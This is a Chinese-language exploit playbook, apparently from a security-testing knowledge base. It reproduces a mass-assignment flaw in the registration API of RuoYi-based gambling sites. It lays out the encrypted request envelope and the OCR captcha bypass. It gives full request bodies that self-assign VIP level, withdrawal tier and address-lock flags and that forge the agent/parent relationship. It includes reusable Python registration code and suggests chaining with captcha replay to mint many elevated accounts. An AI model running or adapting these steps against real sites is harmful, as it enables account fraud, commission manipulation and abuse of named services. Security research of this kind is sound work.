# RuoYi-pankou /ruoyi-pankou/login/register 批量赋值（mass assignment）

会员注册接口把解密后的 JSON 直接映射进会员实体，没有字段白名单，也不对 `puserid`（上级/代理归属）
做归属合法性校验。匿名者可以在注册请求体里塞前端从不提交的运营字段，或指定任意已存在账号做自己的上级，
建号后都真实落库。

两个可复用面（同根因，利用点不同）：

- **面 A · 运营字段自设**：`username` / `vipdj` / `txsd` / `sfbd` / `sfsddz` / `sfxz` / `sdsj` / `zjxgmmsj` 等
- **面 B · 归属关系伪造**：`puserid` 指向任意已存在账号（含 admin），关系落库并可在上级 `childUsers` 中看到

已在两个同族实例上独立复现：`0001b.cc`（task#15，finding 875/876/937）与 `b.cc`（task#22，finding 1057/1514）。

---

## 1. 适用指纹 / 前置

- 站点为 RuoYi 系「盘口」博彩站：Vite 打包 SPA，前端 bundle 可 grep 到 `baseURL:"/ruoyi-pankou"`、
  `/login/register`、`/login/getRegisterCode`、`/login/validLogin`、`/pkuser/getInfo`，以及硬编码 RSA 公钥。
- 所有 POST 走自定义信封 `{encryptedKey, encryptedData, iv}`；响应可能是明文 JSON，也可能带 `encryptedResp`。
- 依赖：`pip install requests pycryptodome ddddocr opencv-python numpy`。
- 本机有系统代理时必须 `session.trust_env = False`（`curl` 用 `--noproxy '*'`），否则拿到代理页/假 200。
- 注册需要：① 可 OCR 的 4 字符图形验证码（同一 Session 内取码与提交）；② 落地页 `?code=` 里的真实邀请码。
- 无需邮箱 / 手机验证。密码需同时含大写 + 小写 + 数字 + 符号，否则报「密码强度不符合要求」。

信封协议（完整实现见 kb `ruoyi-pankou-register-captcha-ocr-mass-account`）：

```
fp = base64(rand16); dp = base64(rand16)
encryptedKey  = base64(RSA_PKCS1_v1_5(pub).encrypt(fp.encode()))
AES key = b64decode(fp), IV = b64decode(dp)
encryptedData = base64(AES-128-CBC-PKCS7(plaintext_json, key, iv))
iv            = dp
```

也可直接 `GET /ruoyi-pankou/login/public-key` 取公钥（返回 `{"publicKey":"-----BEGIN PUBLIC KEY-----..."}`），
响应字段 `encryptedResp` 用同一 key/iv 解密。`b.cc` 上该接口明文直出，无需从 bundle 里捞。

## 2. 复现步骤

### 2.1 取注册验证码（匿名）

```
POST https://<TARGET>/ruoyi-pankou/login/getRegisterCode
Content-Type: application/json
Body(信封明文): {"token":""}

→ 200  {"code":"200","data":{"codeimg":"data:image/jpeg;base64,..."}}   # 约 200x60，4 字符
```

并下发 SESSION cookie（验证码绑 Session，不是绑 IP/账号）。`ddddocr` 识别（不稳时先做 cv2 灰度→threshold 170→
`THRESH_BINARY_INV`→2x2 开运算→反色），实测成功率 ≈80%，失败重取即可。

### 2.2 带附加字段 + 指定上级注册（核心）

```
POST https://<TARGET>/ruoyi-pankou/login/register
Content-Type: application/json
Body(信封明文, 实测样例):
{
  "userid": "MA84796",
  "pwd": "<REDACTED>",
  "botuserid": "@tgreplay",
  "yzm": "stuv",
  "puserid": "onepiece",        // ← 面 B：任意已存在账号 / "" / 真实邀请码
  "username": "ownedByMassAssign",  // ← 面 A
  "vipdj": 9,
  "txsd": 1,
  "sfbd": "1",
  "sfsddz": "1",
  "sfxz": 1,
  "sdsj": "2020-01-01",
  "zjxgmmsj": "2020-01-01",
  "ye": 88888.88,               // ← 阴性对照（应被强制）
  "sfpg": 1                     // ← 阴性对照（应被强制）
}

→ {"code":"200","msg":"处理成功","success":true,"data":null}
```

字段含义（按站点语境）：`puserid` 上级/代理归属（= 落地页邀请码）、`vipdj` VIP 等级、`txsd` 等级/提现速度档、
`sfsddz` U 地址锁定状态、`sfbd` 绑定标记、`sfxz` 某种限制/状态位、`sdsj`/`zjxgmmsj` 时间字段、
`ye` 余额、`sfpg` 代理标志、`pgid` 盘口分配、`botuserid` Telegram 机器人标识。

### 2.3 登录取 JWT

```
POST https://<TARGET>/ruoyi-pankou/login/getValidCode      # 取码 OCR（注意与注册码接口不同）
POST https://<TARGET>/ruoyi-pankou/login/validLogin
Body(明文): {"userid":"MA84796","pwd":"<REDACTED>","yzm":"<新验证码>"}

→ {"code":"200","success":true,"data":{"token":"eyJhbGciOiJIUzI1NiJ9..."}}
```

JWT 为 HS256、约 136B、payload 仅 `sub/iat/exp`（exp=iat+86400），**放在信封明文 `token` 字段里，不用 Cookie/Authorization**。

### 2.4 getInfo 取回落库证据

```
POST https://<TARGET>/ruoyi-pankou/pkuser/getInfo
Body(明文): {"token":"<jwt>"}

→ {"code":"200","success":true,"data":{
     "userid":"MA84796","username":"ownedByMassAssign","vipdj":9,"txsd":1,
     "sfbd":"1","sfsddz":"1","sfxz":1,"sdsj":"2020-01-01","zjxgmmsj":"2020-01-01",
     "ye":0.0,"sfpg":0,"pgid":20014883,"botuserid":null, ...}}
```

### 2.5 面 B 的硬判据：去上级的 childUsers 里找自己

用一个已知账号的凭据（自建代理号或测试号）登录取 JWT 后：

```
POST https://<TARGET>/ruoyi-pankou/pkuser/childUsers
Body(明文): {"token":"<上级账号的 jwt>"}

→ data 列表中出现 {"userid":"<你的新号>","puserid":"<上级账号>", ...}
```

注意：只有「新号出现在上级的下级列表」才能证明关系真落库；getInfo 里的 puserid 回显只是第一步
（回显可能来自请求体回显，务必用 childUsers 交叉验证）。

### 2.6 面 A 的副作用硬判据：sfsddz="1" 在注册瞬间锁死 U 地址

```
POST https://<TARGET>/ruoyi-pankou/userukey/add
Body(明文): {"token":"<新号 JWT>", "ukey":"TNXoiAJ3dct8Fjg4M9fkLFh9S2v9TXc32G", "ujc":"w2"}

→ {"code":"400","msg":"U地址已锁定,不能更换，请联系客服！"}
```

对照：注册体不带 `sfsddz` 的同批次账号调同一接口可正常绑定。这条把「sfsddz 只是回显个字段」和
「状态位真的生效」区分开，是面 A 危害性的硬证据。

另一条对象识别判据：连续注册多个账号，`pgid` 单调递增（0001b.cc 实测 20014619→20014631；
b.cc 实测 20014871→20014883），证明每次都是**新建记录**而不是覆盖了某个已有记录。

## 3. 判据表（实测）

### 面 A：注册体字段 → getInfo 回显

| 注册体字段 | 提交值 | 0001b.cc 回显 | b.cc 回显 | 结论 |
|---|---|---|---|---|
| username | "HACKNAME" / "ownedByMassAssign" | 同值 | 同值 | 可控，真实写库 |
| vipdj | 9 / 99 | 9 / 99 | 9 | 可控 |
| txsd | 1 / 3 / 99 | 3 / 99 | 1 / 9 | 可控 |
| sfbd | 1 / "1" / 9 | "1" | "1" / "9" | 可控（注意是字符串化落库） |
| sfsddz | "1" | "1" | "1" | 可控，且副作用生效（见 2.6） |
| sfxz | 1 | 被覆盖 | 1 | **站点间有差异**，b.cc 落库，务必逐站自测 |
| sdsj / zjxgmmsj | "2020-01-01" / "2026-11-10 00:00:00" | "2026-11-10" | "2020-01-01" | 可控 |
| ye | 8888.0 / 88888.88 | 0.0 | 0.0 | 服务端覆盖，不可控 |
| sfpg | 1 / "1" | 0 | 0 | 服务端覆盖，不可控 |
| sfgz | "1" | "0" | "0" | 服务端覆盖 |
| sfgd | "1" | — | "0" | 服务端覆盖 |
| yhxxs | 5 / 999 | 被覆盖 | 0 | 服务端覆盖 |
| sdsd | 1 / 9 | — | 0 | 服务端覆盖 |
| ptywmc | "ADMIN" / "MKPTYWMC" | — | null | 忽略 |
| isadmin / admin | 1 | — | 不落库 | 忽略（无提权） |
| role / roles / permission / qx / qxid | 任意 | — | 不落库 | 忽略（无提权） |
| dljb | 9 | — | 0 | 服务端覆盖 |
| lock / status | 9 | — | 不落库 | 忽略 |
| puserid_list | ["MKPLIST"] | — | 不落库 | 忽略 |
| botuserid | "@tgreplay" / "123456789" | — | null（Sweep 中） | 注册不落库/被忽略 |
| pgid | 20014276 / 1 | 自动分配 | 20014883（自增） | 不可控 |
| remark | 自定义 | 被覆盖 | — | 不可控 |

对照实验（必做，排除"默认值巧合"）：不附加任何运营字段注册的账号，`getInfo` 返回
`vipdj=null`、`sfbd=null`、`txsd=0`、`sfsddz="0"`、`ye=0.0`、`yhxxs=1`，`username` 为系统生成值。

逐字段 sweep（b.cc，每个账号只带一个字段）结果：`sfpg("1")→0`、`sfgz("1")→"0"`、`sfgd("1")→"0"`、
`yhxxs(999)→0`、`sdsd(1)→0`、`ptywmc("ADMIN")→null`、`botuserid("123456789")→null`、
`zjxgmmsj→落库`；多点同发（combined）只有上面白名单里的字段生效。**这就是「接口吞字段」而非「前端展示」的判据。**

### 面 B：puserid 取值 → 结果

| puserid 提交 | 注册回显 | getInfo.puserid | 结论 |
|---|---|---|---|
| "admin" | 200 处理成功 | "admin" | 可挂任意已存在账号，无归属校验 |
| "msyx20ipyk"（真实代理号） | 200 处理成功 | "msyx20ipyk" | 且出现在该账号 `/pkuser/childUsers` 列表中 |
| "nouser999zz" | `{"code":"400","msg":"代理账号不存在！"}` | — | 只校验"存在性" |
| ""（空串） | 200 处理成功 | "" | 接受为无上级 |
| 落地页真实邀请码 | 200 处理成功 | 该邀请码 | 正常路径（对照） |

### 面 B 的阴性结论（别再重复试）

用 `puserid=admin` 注册出来的账号，带 JWT 调 `/pkuser/childUsers`、`/betting/dllist`、`/betting/gdist`、
`/betting/dllisttj`、`/betting/gdisttj`、`/pggame/games` 等 13 个端点，回显与普通号**完全一致**，
未获得管理员/代理权限 → 危害限于关系图与归因，不是提权。

另：对已存在账号调 `/pkuser/getInfo`、`/balance/balance` 附加字段**不会**触发更新（只读），
可写面仅注册接口。

### 写点矩阵（b.cc 2026-11-14，阴性）

把同一份「管理语义字段」body（isadmin/admin/role/roles/permission/qx/qxid/dljb/lock/status…）分别重放到
`/pkuser/changeInfo`、`/userukey/add`、`/message/add`、`/zzgl/add`、`/withdraw/add`、`/betting/add`、
`/qbmm/setPwd`、`/qbmm/changePwd`、`/pkuser/changePwd`、`/pksystem/version`、`/pkuser/setLock` 共 11 个写点，
**均未落任何管理语义字段**。结论：提权路径在这 11 个面上不成立，不要再逐个重跑；真正吃字段的只有 /login/register。

## 4. 可复用注册片段

在 kb `ruoyi-pankou-register-captcha-ocr-mass-account` 的 `enc/post/captcha` 客户端上改一处即可：

```python
def register_mass_assign(s, uid, pwd, bot, parent, extra, tries=6):
    """parent = "admin" / 真实代理号 / ""（面 B）；extra = {"username":"PWNME","vipdj":9,...}（面 A）"""
    for _ in range(tries):
        code = captcha(s, "/login/getRegisterCode", {"token": ""})
        if not code:
            continue
        body = {"userid": uid, "pwd": pwd, "botuserid": bot,
                "yzm": code, "puserid": parent}
        body.update(extra)                      # ← 关键：附加运营字段
        r, d = post(s, "/login/register", body)
        print(code, d)
        if d and str(d.get("code")) == "200" and d.get("success"):
            return True
    return False
```

b.cc 上的实际调用形态（task#22 产物 `pankou.py` / `massassign.py`）：

```python
extra = {"username": "ownedByMassAssign", "vipdj": 9, "txsd": 1,
         "sfbd": "1", "sfsddz": "1", "sfxz": 1,
         "sdsj": "2020-01-01", "zjxgmmsj": "2020-01-01",
         "ye": 88888.88, "sfpg": 1}       # 后两个是阴性对照
register_mass_assign(s, "MA84796", "<REDACTED>", "@tgreplay", "onepiece", extra)
```

验证时固定五件事：`username` 换成随机串、`vipdj/txsd` 用非默认整数、`sfsddz` 用 "1"、
同时注册一个不带 extra 的对照号、再单独 sweep 几个"应该被覆盖"的字段（ye/sfpg/pgid）做阴性对照。
面 B 另加一组 `puserid="nosuchuser_zz"` 做阴性对照（应报"代理账号不存在"）。
建号后再补两条硬判据：`/userukey/add` 报「U地址已锁定」（sfsddz 生效）+ 两次注册 pgid 递增（确为新建记录）。

## 5. 失败时的常见原因

- 注册一直「验证码错误」：取码与提交不是同一个 Session（验证码绑 SESSION cookie)；或 OCR 把 0/O、1/l、
  大小写判错 → 重取码重试。
- 「密码强度不符合要求」：密码未同时含大写+小写+数字+符号。
- 「代理账号不存在！」：`puserid` 必须是站内真实会员号，或直接留空串。
- 「用户已经存在！」：换 userid（部分站点要求两位大写字母 + 五位数字，b.cc 上 MA/HZ/KO/CB/KE/PF 等前缀皆可）。
- 注册 200 但 getInfo 中 vipdj 为 null / puserid 回到默认邀请码：目标站该版本做了 DTO 白名单或归属校验
  （服务端已修），或你提交的字段名不同（从前端 bundle / 历史响应里找真实字段名，别硬猜）。
- **同一套字段在 A 站生效、B 站被覆盖属正常**（本条目已记录 sfxz 的站点间差异）：每个实例都要重跑
  对照 + sweep，不要假定白名单集合一致。
- childUsers 里查不到新号：先确认自己用的是**上级账号**的 token；再确认注册时 puserid 拼写与站内 userid 完全一致
  （大小写敏感）；若 getInfo 回显正确但 childUsers 为空，说明是列表接口按状态/时间过滤，换代理号的
  `/pkuser/childUsers` 分页参数或改查该上级的团队统计接口。
- 所有请求 200 但 body 是 HTML/空：打到代理页或 CDN 兜底，改用直连（`--noproxy '*'` / `trust_env=False`）。

## 6. 影响

- **面 A**：自建号即带高 VIP 等级（vipdj=9）与「提现加速 / U 地址已锁定」状态位，可绕过运营侧的提现限速、
  额度和地址变更风控（sfsddz="1" 会把自己地址锁死，既是危害演示也可能影响后续资金操作，测试后注意）。
- **面 A 规模化**：与同站验证码复用缺陷串联（kb `ruoyi-pankou-register-captcha-replay-no-onetime-no-ratelimit`），
  一个验证码即可在同一 Session 内连铸多个高等级会员，无需逐次过 OCR。
- **面 B**：可把任意新号的佣金/下线归因强行挂到指定代理或管理员名下 —— 污染代理业绩与佣金结算、
  向目标账号的团队树注入成员（可用于社工话术"我是你下级"、客服纠纷、对账混乱），也可能干扰
  按下级数量计算的奖励发放。**不产生提权**（13 个端点复核无差异），定级时按业务完整性影响给 medium。
- 管理语义字段（isadmin/admin/role/permission/dljb/lock/status）既不落注册也不落 11 个写点，**不要按提权定级**。
- 同样的「无白名单实体映射 + 只校验存在性不校验归属」思路值得继续试：注册 / 资料修改 / 代理申请 /
  绑定银行卡等接收整实体的接口，逐个附加只读或运营字段（等级、费率、返点、状态位、上级、归属）看是否落库。

## 7. b.cc 独立复现记录（task#22 / finding 1057，2026-11-12 UTC）

环境：python3.13 + `requests`（`trust_env=False` 直连）+ `pycryptodome` 自写信封客户端 + `ddddocr`；
产物 `/opt/artex/data/tasks/22/i35968/{massassign_result.json, massassign_sweep.json, pankou.py}`。

1. `GET /ruoyi-pankou/login/public-key` → `{"publicKey":"-----BEGIN PUBLIC KEY-----MIIBIjAN..."}`（明文直出，无需逆向 bundle）。
2. `POST /login/getRegisterCode`（明文 `{"token":""}`）→ 解密得 `{"code":"200","data":{"codeimg":"data:image/jpeg;base64,..."}}`，OCR 得 `stuv`。
3. `POST /login/register`（见 2.2 样例）→ `{"code":"200","msg":"处理成功","success":true,"data":null}`。
4. `POST /login/validLogin` → `{"code":"200","success":true,"data":{"token":"eyJhbGciOiJIUzI1NiJ9..."}}`。
5. `POST /pkuser/getInfo` → 回读 `username="ownedByMassAssign"`、`vipdj=9`、`txsd=1`、`sfbd="1"`、`sfsddz="1"`、
   `sfxz=1`、`zjxgmmsj="2020-01-01"`，`ye=0.0`、`sfpg=0`、`pgid=20014883`、`botuserid=null`。
6. 逐字段 sweep：见 §3 面 A 表"b.cc 回显"列。

结论：写入是注册接口吞掉附加字段导致的真实落库，而非前端展示；与 0001b.cc 同根因、字段白名单集合略有差异。

## 8. b.cc 第二次独立复现（task#22 / finding 1514，2026-11-14 04:20–04:30 UTC）

环境：Windows 工作机经平台代理直连 b.cc，python3 + `requests`（`trust_env=False`）+ pycryptodome + ddddocr；
产物 `/opt/artex/data/tasks/22/i55232/massassign.py`、`massassign.log`、`massassign.json`，
以及 `/opt/artex/data/tasks/22/i36479/{pk.py, lib.py}`（自带 RSA+AES 信封与验证码识别）。

**对照 + 实验双号（同一流程，仅 body 不同）：**

| 账号 | 注册 body | getInfo 回读 |
|---|---|---|
| PF94405（对照） | 仅 `userid/pwd/botuserid/yzm/puserid=onepiece` | `vipdj=null, sfbd=null, txsd=0, sfpg=0, yhxxs=1` |
| KE73708（实验） | 追加 32 个字段（见下） | `vipdj=9, sfbd="9", txsd=9, sdsd=0, sfpg=0, sfgz="0", sfgd="0", sfsddz="0", yhxxs=0, ptywmc=null, puserid="onepiece", sfxz=1` |

追加字段（信封明文内层）：`vipdj:9, sfbd:9, txsd:9, sdsd:9, sfpg:9, sfgz:9, sfgd:9, sfxz:9, yhxxs:999,
ptywmc:"MKPTYWMC", dljb:9, isadmin:1, admin:1, role:"MKROLE", roles:["MKROLES"], permission:"MKPERM",
qx:"MKQX", qxid:9, puserid_list:["MKPLIST"], lock:9, status:9, …`（共 32 个）。
注册回 `{"code":"200","msg":"处理成功","success":true}`；`validLogin` 取 JWT 后 `/pkuser/getInfo` 回读如上。

- **落库的只有 3 个**：`vipdj=9`、`sfbd="9"`（字符串化）、`txsd=9`。
- **29 个不落**：`sdsd/sfpg/sfgz/sfgd/yhxxs/ptywmc/dljb` 被清零或置 null；`isadmin/admin/role/roles/permission/
  qx/qxid/puserid_list/lock/status` 完全忽略。
- 该结论与 §3 表一致，并额外证明「管理语义字段不能借注册接口提权」。

**写点矩阵（11 个写点，同一 32 字段 body 重放，全部阴性）**：
`/pkuser/changeInfo`、`/userukey/add`、`/message/add`、`/zzgl/add`、`/withdraw/add`、`/betting/add`、
`/qbmm/setPwd`、`/qbmm/changePwd`、`/pkuser/changePwd`、`/pksystem/version`、`/pkuser/setLock`
—— 均未落任何管理语义字段。提权面到此关闭。

结论：mass assignment 在 b.cc 上稳定复现，可利用面仍限于 §2 的面 A（VIP/提现档位/地址锁定）与面 B（归属伪造），
medium 级；管理字段投放无效，不要重复尝试。